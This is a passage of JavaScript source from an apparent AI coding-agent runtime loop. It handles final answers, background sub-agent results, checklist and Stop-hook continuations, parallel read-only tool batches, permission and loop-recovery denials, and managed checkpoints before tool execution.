        usedIds.add(call.id);
      }
    }

    const readOnlyBatch =
      toolCalls?.length > 0 &&
      toolCalls.every(
        (call) =>
          _CHECKPOINT_READ_ONLY.has(call?.function?.name) &&
          !effectiveToolOptions.externalToolExecutors?.[call.function.name],
      );
    if (deliveryCheckpoint) {
      consecutiveDeliveryReadRounds = readOnlyBatch
        ? consecutiveDeliveryReadRounds + 1
        : 0;
    }
    if (!toolCalls || toolCalls.length === 0) {
      // A final answer while background sub-agents are still outstanding is
      // premature — their results must not be silently lost. Wait for ALL of
      // them, inject the results, and give the model one more turn to fold
      // them into its real final answer. The iteration budget is the backstop
      // if it keeps spawning more.
      if (backgroundSubAgents.size > 0) {
        yield {
          type: "waiting-background-sub-agents",
          runId,
          count: backgroundSubAgents.size,
        };
        await Promise.all(
          [...backgroundSubAgents.values()].map((e) => e.promise),
        );
        _throwBackgroundUsageFailureState(backgroundUsageFailureState);
        throwIfAborted(signal);
        appendMessages(
          markRuntimeOnlySessionMessage({
            role: "assistant",
            content: msg.content || "",
          }),
        );
        for (const entry of _takeSettledBackgroundSubAgents(
          backgroundSubAgents,
        )) {
          _throwBackgroundSubAgentUsageFailure(entry);
          appendMessages(
            markRuntimeOnlySessionMessage({
              role: "user",
              content:
                _backgroundSubAgentResultText(entry) +
                "\n\nAll background sub-agents have finished. Incorporate their results and give your final answer.",
            }),
          );
          taskProgressTracker.retainChildResult(
            entry.id,
            {
              ...entry.outcome?.result,
              error: entry.outcome?.error,
            },
            runId,
          );
          yield {
            type: "background-sub-agent-result",
            runId,
            subAgentId: entry.id,
            role: entry.role,
            error: entry.outcome?.error || null,
            summary: entry.outcome?.result?.summary || null,
            report: entry.outcome?.result?.report ?? null,
            childBinding: entry.recoveryBinding?.() || null,
          };
        }
        continue;
      }
      if (pendingSubtreeMutations.size) {
        const pending = [...pendingSubtreeMutations.values()];
        if (!subtreeMutationReprompted && budget.remaining() > 0) {
          subtreeMutationReprompted = true;
          appendMessages(
            markRuntimeOnlySessionMessage({
              role: "assistant",
              content: msg.content || "",
            }),
          );
          appendMessages(
            markRuntimeOnlySessionMessage({
              role: "user",
              content:
                "Runtime status: these mutations were deferred before any effect: " +
                JSON.stringify(pending) +
                ". Review the authoritative subtree instructions already returned. " +
                "If still authorized and appropriate, explicitly issue the required tool call. " +
                "Do not bypass rules or perform a prohibited write. Otherwise report the unfinished work and its blocker. " +
                "A promise to retry does not execute the mutation.",
            }),
          );
          yield {
            type: "iteration-warning",
            message:
              "Subtree-deferred mutations remain unexecuted; one recovery turn requested.",
          };
          continue;
        }
        yield {
          type: "response-complete",
          content:
            (msg.content ? msg.content + "\n\n" : "") +
            "Incomplete: subtree-deferred mutations remain unexecuted.",
        };
        yield {
          type: "run-ended",
          runId,
          reason: "deferred-mutation-unresolved",
          pendingMutations: pending,
        };
        return;
      }
      const continuation = await nativeDeliveryRecovery?.continuation(
        budget.remaining(),
      );
      if (nativeDeliveryRecovery)
        yield* nativeDeliveryRecovery.takeImportChecks();
      if (continuation) {
        appendMessages(
          markRuntimeOnlySessionMessage({
            role: "assistant",
            content: msg.content || "",
          }),
        );
        if (deliveryState && continuation.issues?.length) {
          draftFeedback = continuation;
        } else {
          appendMessages(
            markRuntimeOnlySessionMessage({
              role: "user",
              content: continuation.prompt,
            }),
          );
        }
        const evidence = {
          ...continuation,
          ...nativeDeliveryRecovery.physicalState?.(budget.remaining()),
        };
        delete evidence.prompt;
        yield { type: "native-delivery-recovery", ...evidence };
        continue;
      }
      if (
        usesTaskChecklist &&
        hasUnfinishedTaskChecklist &&
        options.shouldYieldToUser?.() !== true
      ) {
        if (
          !taskContinuationBlocked &&
          changeReviewState.usageKnown !== false &&
          lastTaskContinuationEpoch !== taskProgressTracker.epoch
        ) {
          if (!budget.hasRemaining()) continue;
          // Each additional nudge requires observed work since the previous
          // one. Checklist edits alone do not advance that progress tracker.
          lastTaskContinuationEpoch = taskProgressTracker.epoch;
          appendMessages(
            markRuntimeOnlySessionMessage({
              role: "assistant",
              content: msg.content || "",
            }),
            markRuntimeOnlySessionMessage({
              role: "user",
              content:
                "Your current task checklist still has work to do. Carry out the next authorized step with the available tools and verify the result. If the checklist is stale, reconcile it with what you actually verified. If a concrete blocker prevents progress, report it without retrying a denied action.",
            }),
          );
          yield {
            type: "iteration-warning",
            message: "Continuing the active task checklist.",
          };
          continue;
        }
        await _awaitBackgroundUsageSettlement(
          backgroundSubAgents,
          backgroundUsageFailureState,
        );
        yield* _drainSubAgentUsage(subAgentUsageSink);
        yield {
          type: "response-complete",
          content:
            "Incomplete: the current task checklist still has unfinished work." +
            (msg.content ? `\n\n${msg.content}` : ""),
        };
        yield { type: "run-ended", runId, reason: "task-checklist-unresolved" };
        return;
      }
      // Author completion is provisional until the independent review phase.
      if (
        options.reviewChanges === true &&
        hasFileContentChanges &&
        !changeReviewState.requested &&
        changeReviewState.usageKnown !== false
      ) {
        beginChangeReview(msg);
        yield {
          type: "iteration-warning",
          message: "Reviewing changed files against the task before finishing.",
        };
        continue;
      }
      // Surface the final answer's extended-thinking reasoning (Anthropic, when
      // --think is on) so non-streaming consumers (the REPL) can show it. The
      // streaming path forwards reasoning live via onThinking instead.
      const _thinking = Array.isArray(msg._thinkingBlocks)
        ? msg._thinkingBlocks
            .map((b) => b.thinking || "")
            .join("")
            .trim()
        : typeof msg._openaiReasoningSummary === "string"
          ? msg._openaiReasoningSummary.trim()
          : "";
      // Claude Code 2.1.183 parity: a turn that produced ONLY extended-thinking
      // (no visible text, no tool calls) would otherwise complete silently with
      // an empty answer — the user sees nothing. Re-prompt the model ONCE to
      // surface its actual response. Mirrors the Stop-hook continuation path
      // below (push assistant turn + a user nudge, then continue). Scoped to the
      // thinking-only case so a genuinely empty completion (no thinking) still
      // ends instead of looping.
      const _contentEmpty = !String(msg.content || "").trim();
      if (_contentEmpty && _thinking && !emptyThinkingReprompted) {
        emptyThinkingReprompted = true;
        appendMessages(
          markRuntimeOnlySessionMessage({ role: "assistant", content: "" }),
        );
        appendMessages(
          markRuntimeOnlySessionMessage({
            role: "user",
            content:
              "You ended your turn with only internal reasoning and no visible " +
              "response. Please provide your actual answer now.",
          }),
        );
        yield { type: "empty-thinking-reprompt", runId };
        continue;
      }
      yield {
        type: "response-complete",
        content: msg.content || "",
        ...(_thinking ? { thinking: _thinking } : {}),
      };
      // settings.json Stop hooks: a `block` decision FORCES the agent to keep
      // going instead of stopping — the reason is injected as a new instruction.
      // `stop_hook_active` lets the hook avoid an infinite loop; the iteration
      // budget is the hard backstop.
      if (!hermeticExecution && options.settingsHooks) {
        let stopOutcome = null;
        try {
          stopOutcome = await runObserveHooks(
            options.settingsHooks,
            "Stop",
            {
              stop_hook_active: stopHookActive,
              final_response: String(msg.content || "").substring(0, 2000),
              session_id: options.sessionId || null,
            },
            { cwd: options.cwd || process.cwd() },
          );
          const failures = (stopOutcome?.results || []).filter(
            (result) =>
              result?.nonBlockingError === true ||
              result?.malformedDecision === true ||
              result?.breakerOpen === true,
          );
          if (failures.length > 0) {
            emitHooksV2Event("StopFailure", {
              schema_version: 1,
              session_id: options.sessionId || null,
              run_id: runId,
              phase: "stop-hook",
              failures: failures.map((failure) => ({
                command: failure.command || null,
                exit_code: failure.exitCode ?? null,
                reason: failure.reason || failure.error || null,
              })),
            });
          }
        } catch (error) {
          emitHooksV2Event("StopFailure", {
            schema_version: 1,
            session_id: options.sessionId || null,
            run_id: runId,
            phase: "stop-hook",
            reason: error?.message || String(error),
          });
          stopOutcome = null; // never affect the run outcome
        }
        if (stopOutcome && stopOutcome.decision === "block") {
          stopHookActive = true;
          appendMessages(
            markRuntimeOnlySessionMessage({
              role: "assistant",
              content: msg.content || "",
            }),
          );
          appendMessages(
            markRuntimeOnlySessionMessage({
              role: "user",
              content:
                stopOutcome.reason ||
                "A Stop hook requested that you keep working.",
            }),
          );
          yield {
            type: "stop-hook-continue",
            runId,
            reason: stopOutcome.reason || null,
          };
          continue;
        }
      }
      if (independentReviewContext?.active) {
        changeReviewState.independentReviewPending = false;
      }
      yield { type: "run-ended", runId, reason: "complete" };
      return;
    }

    // Intermediate-step reasoning (Anthropic, --think): the model's reasoning
    // before it chose these tool calls. Streaming consumers already get it live
    // via onThinking, so only surface it as an event for non-streaming consumers
    // (the REPL) — keeps it out of the --include-partial-messages stream.
    if (
      !options.onThinking &&
      (Array.isArray(msg._thinkingBlocks) ||
        typeof msg._openaiReasoningSummary === "string")
    ) {
      const _stepThinking = Array.isArray(msg._thinkingBlocks)
        ? msg._thinkingBlocks
            .map((b) => b.thinking || "")
            .join("")
            .trim()
        : msg._openaiReasoningSummary.trim();
      if (_stepThinking) yield { type: "thinking", text: _stepThinking };
    }

    // Add assistant message with tool calls
    appendMessages(msg);
    readFileLoopGuard.startBatch();
    // A reused ID must not inherit provenance if dispatch is rejected or a
    // hook settles it without reaching the normal tool-result serializer.
    for (const call of toolCalls) readTelemetry.record(call, null);

    // The next canonical plan can evict a page even when it was present
    // in the last request. Keep authorized rereads self-contained. The
    // loop guard still controls when a reread is allowed.
    const serializeForNextRequest = (call, result, error) => {
      const name = call.function.name;
      const serialized = toolResultForModel(
        name,
        result,
        name === "read_file" && canonicalProviderContext?.plan
          ? []
          : requestMessages,
      );
      if (!error && !effectiveToolOptions.externalToolExecutors?.[name])
        readTelemetry.record(call, serialized);
      return serialized;
    };

    // The context planner retains or drops an assistant call group as a unit.
    // Budget each page against all built-in read-only siblings. An unpaged
    // list_dir still consumes space alongside a read_file or search_files.
    const readFilePageMaxChars =
      canonicalProviderContext?.plan &&
      readOnlyBatch &&
      toolCalls.some(
        (call) =>
          call.function.name === "read_file" ||
          call.function.name === "search_files",
      )
        ? readBatchPageMaxChars(canonicalProviderContext.plan, toolCalls)
        : undefined;

    // Concurrent READ-ONLY batch (latency optimization). When every call in the
    // turn is a well-formed read-only built-in (pure fs/DB reads — no mutation,
    // no process spawn, no shared-state writes) and there is no interactive
    // confirmer in play, run them concurrently so wall-clock drops from the SUM
    // of the reads to their MAX — the common "read these N files" case. Crucially,
    // Every `tool-executing` boundary is YIELDED before dispatch, giving the
    // host a chance to durably record every call. Tool results stay in call order;
    // correlation stays deterministic even though the reads themselves overlap.
    // Any mutating/unknown/MCP tool in the batch, a single call, an interactive
    // session (concurrent prompts would race), or `parallelReadOnlyTools: false`
    // falls through to the strictly sequential loop below.
    const parallelReads =
      !remoteReadLoopGuard.recoveryHint &&
      !readToolRecoveryPaused &&
      options.parallelReadOnlyTools !== false &&
      !taskRecoveryTurn &&
      toolCalls.length > 1 &&
      !toolContext.permissionConfirm &&
      toolCalls.every((call) => {
        const name = call?.function?.name;
        if (
          typeof name !== "string" ||
          pausedTools.has(name) ||
          !_CHECKPOINT_READ_ONLY.has(name)
        )
          return false;
        const args = parseToolArguments(call.function.arguments);
        if (args === null) return false;
        // A synchronous filename search can drain sibling read deadlines.
        return (
          name !== "search_files" ||
          Boolean(args.content_search) ||
          (typeof args.path === "string" && args.path.length > 0)
        );
      });
    if (parallelReads) {
      throwIfAborted(signal);
      const turnId = `${runId}:t${budget.consumed}`;
      const toolBatchRecords = [];
      const prepared = toolCalls.map((call) => {
        const toolArgs = parseToolArguments(call.function.arguments);
        const workflowBinding = _workflowToolEffectBinding(
          workflowEffectId,
          workflowEffectId ? (workflowChildEffectSequence += 1) : 0,
          call.id,
          call.function.name,
        );
        return { call, toolArgs, workflowBinding };
      });
      // Yield every start boundary before dispatch. Async-generator consumers
      // persist each boundary before asking for the next item, so by the time
      // this loop finishes all parallel calls have durable started records.
      const startedPrepared = [];
      try {
        throwIfAborted(signal);
        _throwBackgroundUsageFailureState(backgroundUsageFailureState);
        for (const { call, toolArgs, workflowBinding } of prepared) {
          yield {
            type: "tool-executing",
            tool: call.function.name,
            args: toolArgs,
            tool_use_id: call.id,
            turn_id: `${runId}:t${budget.consumed}`,
            ...(workflowBinding || {}),
          };
          startedPrepared.push({ call, toolArgs, workflowBinding });
          throwIfAborted(signal);
        }
        _throwBackgroundUsageFailureState(backgroundUsageFailureState);
      } catch (admissionFailure) {
        for (const { call, workflowBinding } of startedPrepared) {
          yield {
            type: "tool-result",
            tool: call.function.name,
            result: { error: "Tool execution cancelled before dispatch" },
            error: "tool execution cancelled before dispatch",
            tool_use_id: call.id,
            turn_id: `${runId}:t${budget.consumed}`,
            ...(workflowBinding || {}),
          };
        }
        throw admissionFailure;
      }
      // Only after every start has been consumed do we kick every read off.
      // Settle each promise into {result,error} so an abort before its ordered
      // result is consumed can never surface an unhandled rejection.
      const inflight = prepared.map(({ call, toolArgs, workflowBinding }) => {
        const promise = executeTool(call.function.name, toolArgs, {
          ...toolContext,
          readFilePageMaxChars,
          toolCallId: call.id,
          turnId: `${runId}:t${budget.consumed}`,
          ...(workflowBinding || {}),
        }).then(
          (result) => ({ result, error: null }),
          (err) => ({
            result: {
              error: err.message,
              ...(workflowBinding
                ? {
                    code: "CC_WORKFLOW_NESTED_TOOL_EXECUTION_THROWN",
                    outcomeUnknown: true,
                  }
                : {}),
            },
            error: err.message,
            fatalError: isFormalBudgetError(err) ? err : null,
          }),
        );
        return { call, toolArgs, workflowBinding, promise };
      });
      for (const { call, toolArgs, workflowBinding, promise } of inflight) {
        throwIfAborted(signal);
        _throwBackgroundUsageFailureState(backgroundUsageFailureState);
        const {
          result: toolResult,
          error: toolError,
          fatalError,
        } = await promise;
        if (fatalError) throw fatalError;
        throwIfAborted(signal);
        recordSubtreeMutation(call.function.name, toolArgs, toolResult);
        const taskAdvanced = recordTaskProgress(
          call.function.name,
          toolResult,
          toolArgs,
          runId,
        );
        remoteReadLoopGuard.record(
          call.function.name,
          toolResult,
          toolArgs,
          taskAdvanced,
        );
        readFileLoopGuard.record(
          call.function.name,
          toolResult,
          taskAdvanced,
          fileDeliveryInProgress &&
            !effectiveToolOptions.externalToolExecutors?.[call.function.name]
            ? toolArgs
            : null,
          call.id,
        );
        const failed = emitToolHookLifecycle({
          tool: call.function.name,
          args: toolArgs,
          result: toolResult,
          error: toolError,
          sessionId: options.sessionId || null,
          turnId,
          toolUseId: call.id,
          cwd: options.cwd || process.cwd(),
          emit: lifecycleHookEmitter,
        });
        toolBatchRecords.push({
          tool: call.function.name,
          toolUseId: call.id,
          failed,
        });
        const warningMsg = budget.toWarningMessage();
        const resultStr = serializeForNextRequest(call, toolResult, failed);
        const toolContent = warningMsg
          ? `${resultStr}\n\n${warningMsg}`
          : resultStr;
        const decision = permissionDecision(
          call.id,
          call.function.name,
          toolResult,
        );
        yield {
          type: "tool-result",
          tool: call.function.name,
          result: toolResult,
          error: toolError,
          tool_use_id: call.id,
          turn_id: `${runId}:t${budget.consumed}`,
          ...(workflowBinding || {}),
          permission_decision_id: decision?.id || null,
          permission_decision: decision,
        };
        const nestedOutcomeUnknown = _workflowNestedToolOutcomeUnknown(
          workflowBinding,
          call.function.name,
          toolResult,
        );
        if (nestedOutcomeUnknown) throw nestedOutcomeUnknown;
        appendMessages({
          role: "tool",
          content: toolContent,
          tool_call_id: call.id,
        });
      }
      emitToolBatchHookLifecycle({
        records: toolBatchRecords,
        sessionId: options.sessionId || null,
        turnId,
        cwd: options.cwd || process.cwd(),
        parallel: true,
        emit: lifecycleHookEmitter,
      });
      continue; // all read results in place — back to the LLM call
    }

    const turnId = `${runId}:t${budget.consumed}`;
    const toolBatchRecords = [];
    for (const call of toolCalls) {
      throwIfAborted(signal);
      _throwBackgroundUsageFailureState(backgroundUsageFailureState);
      const fn = call?.function;
      const toolName = fn?.name;
      // A malformed tool call (no `function` / no `name` — a provider quirk or a
      // bad MCP tool definition) must not crash the whole turn with a TypeError.
      // Record an error tool result so the assistant turn stays BALANCED — a
      // tool_call without its matching tool_result wedges strict providers
      // (Anthropic/Bedrock) on the very next request — and let the model recover
      // on the following iteration instead of the run dying on a recoverable
      // malformed call.
      if (typeof toolName !== "string" || !toolName) {
        const reason = "malformed tool call: missing function name";
        emitToolHookLifecycle({
          tool: "(unknown)",
          args: null,
          result: { error: reason },
          error: reason,
          sessionId: options.sessionId || null,
          turnId,
          toolUseId: call?.id || null,
          cwd: options.cwd || process.cwd(),
          emit: lifecycleHookEmitter,
        });
        toolBatchRecords.push({
          tool: "(unknown)",
          toolUseId: call?.id || null,
          failed: true,
        });
        yield {
          type: "tool-result",
          tool: "(unknown)",
          result: { error: reason },
          error: reason,
          tool_use_id: call?.id || null,
          turn_id: `${runId}:t${budget.consumed}`,
        };
        appendMessages({
          role: "tool",
          content: `Error: ${reason}.`,
          tool_call_id: call?.id,
        });
        continue;
      }
      let toolArgs = parseToolArguments(fn.arguments);
      if (toolArgs === null) {
        const result = {
          code: TOOL_ARGUMENTS_INVALID_CODE,
          execution_started: false,
          error:
            "Tool arguments must be a valid JSON object. No tool was executed. " +
            "Issue a new call with valid arguments if still appropriate.",
        };
        yield {
          type: "tool-pre-execution-denied",
          tool: toolName,
          tool_use_id: call.id,
          turn_id: turnId,
          preExecutionDenied: true,
          execution_started: false,
        };
        yield {
          type: "tool-result",
          tool: toolName,
          result,
          error: result.error,
          tool_use_id: call.id,
          turn_id: turnId,
          preExecutionDenied: true,
          execution_started: false,
        };
        appendMessages({
          role: "tool",
          content: JSON.stringify(result),
          tool_call_id: call.id,
        });
        continue;
      }

      // Page an oversized section only when recovery would otherwise deny
      // it. Never rewrite a pinned cursor or relax a paused tool. The bounded
      // arguments still go through the normal loop, path and approval checks.
      if (
        taskRecoveryTurn &&
        toolName === "read_file" &&
        !readToolRecoveryPaused &&
        !pausedTools.has(toolName) &&
        typeof toolArgs.path === "string" &&
        Number.isSafeInteger(toolArgs.offset) &&
        toolArgs.offset > 0 &&
        Number.isSafeInteger(toolArgs.limit) &&
        toolArgs.limit > 80 &&
        toolArgs.fileVersion === undefined &&
        toolArgs.column === undefined
      ) {
        const file = path.resolve(
          toolContext.cwd || process.cwd(),
          toolArgs.path,
        );
        if (!readFileLoopGuard.canContinue(file, toolArgs)) {
          const page = { ...toolArgs, limit: 80 };
          if (readFileLoopGuard.canContinue(file, page)) toolArgs = page;
        }
      }

      // Capability and exact-path authority must settle before any checkpoint,
      // hook, or observationally stronger `tool-executing` event. The same
      // preflight runs again inside executeTool to prevent call-site drift.
      const editRecoveryRead =
        toolName === "read_file" &&
        (toolArgs?.hashed === true || !pausedTools.has(toolName)) &&
        typeof toolArgs?.path === "string" &&
        readFileLoopGuard.canRecoverEdit(
          path.resolve(toolContext.cwd || process.cwd(), toolArgs.path),
          toolArgs,
        );
      const continuationPath =
        readToolRecoveryPaused &&
        toolName === "read_file" &&
        typeof toolArgs?.path === "string"
          ? path.resolve(toolContext.cwd || process.cwd(), toolArgs.path)
          : null;
      const earlyAuthorityDenial =
        ((pausedTools.has(toolName) && !editRecoveryRead) ||
        (readToolRecoveryPaused &&
          toolName === "read_file" &&
          !editRecoveryRead &&
          !(
            continuationPath &&
            (readFileLoopGuard.canFollowSearch(continuationPath, toolArgs) ||
              readFileLoopGuard.canFollowRecoveryRead(
                continuationPath,
                toolArgs,
              ) ||
              readFileLoopGuard.canFollowVisiblePage(
                continuationPath,
                toolArgs,
              ))
          )) ||
        remoteReadLoopGuard.shouldPause(toolName, toolArgs) ||
        (taskRecoveryTurn &&
          toolName === "read_file" &&
          !(
            typeof toolArgs?.path === "string" &&
            readFileLoopGuard.canContinue(
              path.resolve(toolContext.cwd || process.cwd(), toolArgs.path),
              toolArgs,
            )
          )) ||
        (taskRecoveryTurn &&
          (toolName === "web_fetch" || toolName === "web_search") &&
          !remoteReadLoopGuard.canContinue(toolName, toolArgs))
          ? {
              success: false,
              code: TOOL_RECOVERY_PAUSED_CODE,
              error:
                toolName === "read_file" &&
                taskRecoveryTurn &&
                !readToolRecoveryPaused &&
                !pausedTools.has(toolName)
                  ? "This read_file request was not executed during loop recovery. " +
                    (Number.isSafeInteger(toolArgs?.limit) &&
                    toolArgs.limit > 80
                      ? "The requested limit exceeds 80 lines. "
                      : "") +
                    "Do not repeat a paused cursor. Request an unreviewed section with explicit offset and limit (1–80 lines). This refusal does not block edits. Use retained evidence for authorized changes with the tools offered, then verify the saved file."
                  : `${toolName} is paused for loop recovery and was not executed. Use retained findings for an authorized action or report the specific blocker; do not repeat or disguise this call.`,
              ...(cursorReadAvailable && continuationPath
                ? {
                    nextReads: readFileLoopGuard.continuationReads(
                      continuationPath,
                      toolArgs,
                    ),
                  }
                : {}),
            }
          : null) ||
        explicitPrCloseActionGuard.admission(toolName, toolArgs) ||
        preflightToolExecutionAuthority(toolName, toolArgs, toolContext);
      if (earlyAuthorityDenial) {
        if (
          earlyAuthorityDenial.code === TOOL_RECOVERY_PAUSED_CODE &&
          toolName === "read_file" &&
          typeof toolArgs?.path === "string"
        ) {
          const file = path.resolve(
            toolContext.cwd || process.cwd(),
            toolArgs.path,
          );
          const range = readFileLoopGuard.visibleReadRange(file, toolArgs);
          const tail =
            !pausedTools.has(toolName) &&
            readFileLoopGuard.savedReadTail(file, toolArgs);
          if (range) {
            earlyAuthorityDenial.visibleRange = range;
            earlyAuthorityDenial.error =
              "read_file was paused and did not run. The previous result for lines " +
              range.startLine +
              "-" +
              range.endLine +
              " is still visible and covers this section. Reuse that result without repeating the read.";
          } else if (tail) {
            earlyAuthorityDenial.nextReads = [{ ...tail }];
            earlyAuthorityDenial.error =
              "read_file was paused and did not run. To finish the clipped saved-file read, use the exact arguments in nextReads[0].";
          }
        }
        remoteReadLoopGuard.record(toolName, earlyAuthorityDenial, toolArgs);
        readFileLoopGuard.record(
          toolName,
          earlyAuthorityDenial,
          recordTaskProgress(toolName, earlyAuthorityDenial, toolArgs, runId),
        );
        const resultStr = capToolResultString(
          safeStringifyToolResult(earlyAuthorityDenial),
        );
        const decision = permissionDecision(
          call.id,
          toolName,
          earlyAuthorityDenial,
        );
        const preExecutionDenied =
          earlyAuthorityDenial.code === TOOL_RECOVERY_PAUSED_CODE ||
          earlyAuthorityDenial.code === "CC_PLAN_TOOL_ARGS_NOT_APPROVED" ||
          (GUARDED_FILE_MUTATION_TOOLS.has(toolName) &&
            EXACT_FILE_MUTATION_SCOPE_TOOL_NAMES.has(toolName) &&
            earlyAuthorityDenial.policy?.decision === "deny" &&
            earlyAuthorityDenial.policy.via === "exact-file-mutation-scope");
        if (preExecutionDenied) {
          // Declare the rejected request without an execution/ledger boundary
          // or its arguments. Consumers can pair the refusal by provider ID.
          yield {
            type: "tool-pre-execution-denied",
            tool: toolName,
            tool_use_id: call.id,
            turn_id: `${runId}:t${budget.consumed}`,
            preExecutionDenied: true,
            execution_started: false,
          };
        }
        yield {
          type: "tool-result",
          tool: toolName,
          result: earlyAuthorityDenial,
          error: earlyAuthorityDenial.error,
          execution_started: false,
          ...(preExecutionDenied ? { preExecutionDenied: true } : {}),
          tool_use_id: call.id,
          turn_id: `${runId}:t${budget.consumed}`,
          permission_decision_id: decision?.id || null,
          permission_decision: decision,
        };
        appendMessages({
          role: "tool",
          content: resultStr,
          tool_call_id: call.id,
        });
        const failed = emitToolHookLifecycle({
          tool: toolName,
          args: toolArgs,
          result: earlyAuthorityDenial,
          error: earlyAuthorityDenial.error,
          sessionId: options.sessionId || null,
          turnId,
          toolUseId: call.id,
          cwd: options.cwd || process.cwd(),
          emit: lifecycleHookEmitter,
        });
        toolBatchRecords.push({
          tool: toolName,
          toolUseId: call.id,
          failed,
        });
        continue;
      }

      // Auto-checkpoint the work tree before a mutating tool (opt-in), so the
      // user can `cc checkpoint restore` back to just before this call.
      const cpId = await _autoCheckpointBeforeTool(
        toolContext,
        toolName,
        toolArgs,
      );
      if (cpId)
        yield {
          type: "checkpoint",
          id: cpId,
          tool: toolName,
          tool_use_id: call.id,
          turn_id: `${runId}:t${budget.consumed}`,
        };

      let managedCheckpointHandle = null;
      let managedCheckpointPreparationError = null;
      let workflowBinding = null;
      try {
        managedCheckpointHandle = beginManagedToolCheckpoint({
          enabled: toolContext.managedCheckpoint === true,
          readOnly: isCheckpointReadOnly(toolContext, toolName, toolArgs),
          broker,
          workspaceRoot: toolContext.cwd || process.cwd(),
          stateDir: toolContext.managedCheckpointStateDir || undefined,
          runId,
          taskKey: `${runId}:t${budget.consumed}:${call.id}:${toolName}`,
          toolName,
          toolArgs,
          externalToolExecutor:
            toolContext.externalToolExecutors?.[toolName] || null,
          unmanagedWriterReason:
            _managedCheckpointUncoveredWriterReason(toolContext),
          exclusions: toolContext.managedCheckpointExclusions || [],
        });
      } catch (error) {
        managedCheckpointPreparationError = error;
        yield {
          type: "managed-checkpoint-error",
          phase: "prepare",
          tool: toolName,
          error: error.message,
          code: error.code || null,
          coverage: "none",
          tool_use_id: call.id,
          turn_id: `${runId}:t${budget.consumed}`,
        };
      }
      let managedCheckpointSettled = managedCheckpointHandle?.skipped === true;
      let managedCheckpointSettlementAttempted = false;
      try {
        if (managedCheckpointHandle) {
          yield {
            type: "managed-checkpoint",
            phase: managedCheckpointHandle.skipped ? "unavailable" : "prepared",
            id: managedCheckpointHandle.checkpointId || null,
            transaction_id: managedCheckpointHandle.transactionId || null,
            tool: toolName,
            coverage: managedCheckpointHandle.skipped
              ? managedCheckpointHandle.coverage
              : managedCheckpointHandle.prepared?.coverage || "partial",
            reason: managedCheckpointHandle.reason || null,
            tool_use_id: call.id,
            turn_id: `${runId}:t${budget.consumed}`,
          };
        }

        // A preparation failure is a strict admission failure: the tool never
        // starts, so do not emit the observationally stronger `tool-executing`
        // event. Consumers use that event to bind hooks, telemetry and turns to
        // an actual invocation.
        if (!managedCheckpointPreparationError) {
          workflowBinding = _workflowToolEffectBinding(
            workflowEffectId,
            workflowEffectId ? (workflowChildEffectSequence += 1) : 0,
            call.id,
            toolName,
          );
          yield {
            type: "tool-executing",
            tool: toolName,
            args: toolArgs,
            tool_use_id: call.id,
            turn_id: `${runId}:t${budget.consumed}`,
            ...(workflowBinding || {}),
            ...(managedCheckpointHandle
              ? {
                  managedCheckpointBinding: managedToolCheckpointBinding(
                    managedCheckpointHandle,
                  ),
                }
              : {}),
          };
          // The event yield is a host persistence boundary. A detached child's
          // fatal usage write can settle while the consumer handles it; fence
          // the next (possibly provider-backed) tool immediately before start.
          try {
            _throwBackgroundUsageFailureState(backgroundUsageFailureState);
          } catch (backgroundFailure) {
            yield {
              type: "tool-result",
              tool: toolName,
              result: {
                error:
                  "Tool execution blocked by an authoritative background usage persistence failure",
              },
              error: "authoritative background usage persistence failure",
              tool_use_id: call.id,
              turn_id: `${runId}:t${budget.consumed}`,
              ...(workflowBinding || {}),
            };
            throw backgroundFailure;
          }
        }

        let toolResult;
        let toolError = null;
        // Per-span unified ids (P2 observability): a tool span carries its turn.id
        // (correlating with the model span of the same iteration), the provider's
        // tool_use.id (so a tool-result event can be tied back to its call), and —
        // when auto-checkpoint fired before a mutating tool — the checkpoint.id the
        // user could restore to. All normalized through buildTelemetryAttributes.
        // tool_arguments CONTENT is opt-in (--otlp-content): the alias key is only
        // present when explicitly enabled, so by default the field is omitted
        // entirely (byte-identical default OTLP), and even opted-in it's length-
        // capped by redactContent. Mirrors the run-level content.prompt opt-in.
        const toolContentOptIn = options.otlpIncludeContent === true;
        const toolIdAttrs = recorder
          ? buildTelemetryAttributes(
              {
                turnId: `${runId}:t${budget.consumed}`,
                toolUseId: call.id,
                checkpointId: cpId || undefined,
                ...(toolContentOptIn ? { toolArguments: toolArgs } : {}),
              },
              { includeContent: toolContentOptIn },
            )
          : null;
        if (managedCheckpointPreparationError) {
          toolError = managedCheckpointPreparationError.message;
          toolResult = {
            error: `[Managed checkpoint] Preparation failed; "${toolName}" was blocked before execution: ${managedCheckpointPreparationError.message}`,
            managedCheckpoint: {
              status: "not_started",
              coverage: "none",
              code: managedCheckpointPreparationError.code || null,
            },
          };
        } else {
          try {
            toolResult = await _withSpan(
              recorder,
              "agent.tool",
              { "tool.name": toolName, ...(toolIdAttrs || {}) },
              () =>
                executeTool(toolName, toolArgs, {
                  ...toolContext,
                  readFilePageMaxChars,
                  toolCallId: call.id,
                  turnId: `${runId}:t${budget.consumed}`,
                  ...(workflowBinding || {}),
                }),
              (span, r) => {
                span.setAttribute(
                  "tool.is_error",
                  !!(r && typeof r === "object" && r.error),
                );
                // permission.decision_id (P2): a GATED tool result carries a
                // `policy` (deny / ask-fail / host-block / sandbox); allow-path
                // tools execute with no distinct decision. Stamp a stable id
                // (derived from the call + gate, so it's recomputable from the
                // tool-result's policy + tool_call_id) plus the low-cardinality
                // decision, letting a blocked tool span be tied to its decision.
                const decision =
                  r && typeof r === "object"
                    ? permissionDecision(call.id, toolName, r)
                    : null;
                if (decision?.id) {
                  const permAttrs = buildTelemetryAttributes({
                    decisionId: decision.id,
                    "permission.decision": decision.decision,
                  });
                  if (permAttrs["permission.decision_id"]) {
                    span.setAttribute(
                      "permission.decision_id",
                      permAttrs["permission.decision_id"],
                    );
                  }
                  if (permAttrs["permission.decision"]) {
                    span.setAttribute(
                      "permission.decision",
                      permAttrs["permission.decision"],
                    );
                  }
                }
              },
              "tool_error",
            );
          } catch (err) {
            if (
              isEvolutionIngressFailure(err) ||
              isFormalBudgetError(err) ||
              err?.runtimeLedgerPersistence === true
            )
              throw err;
            toolResult = {
              error: err.message,
              ...(workflowBinding
                ? {
                    code: "CC_WORKFLOW_NESTED_TOOL_EXECUTION_THROWN",
                    outcomeUnknown: true,
                  }
                : {}),
            };
            toolError = err.message;
          }
        }
        if (recorder) recorder.counter("agent.tool.calls", 1);

        if (managedCheckpointHandle) {
          const interrupted = signal?.aborted === true;
          const toolSucceeded =
            !interrupted &&
            !toolError &&
            !(toolResult && typeof toolResult === "object" && toolResult.error);
          try {
            managedCheckpointSettlementAttempted = true;
            const managedCheckpoint = settleManagedToolCheckpoint(
              managedCheckpointHandle,
              {
